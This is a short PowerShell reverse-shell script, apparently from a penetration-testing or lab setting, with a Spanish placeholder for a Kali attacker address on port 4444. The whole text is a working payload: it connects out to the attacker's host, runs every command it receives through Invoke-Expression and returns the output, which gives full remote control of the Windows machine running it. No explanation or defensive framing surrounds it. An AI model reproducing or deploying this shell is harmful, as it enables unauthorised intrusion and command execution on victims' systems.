     $client = New-Object System.Net.Sockets.TCPClient("IP-de-Kali", 4444);
     $stream = $client.GetStream();
     $reader = New-Object System.IO.StreamReader($stream);
     $writer = New-Object System.IO.StreamWriter($stream);
     $writer.AutoFlush = $true;

     while ($true) {
         $data = $reader.ReadLine();
         
         
         if ($data -eq "exit") { break }

         try {
             $result = Invoke-Expression $data 2>&1 | Out-String;
             $writer.WriteLine($result);
         } catch {
             $writer.WriteLine("Error: $_");
         }

         $writer.Flush();
     }
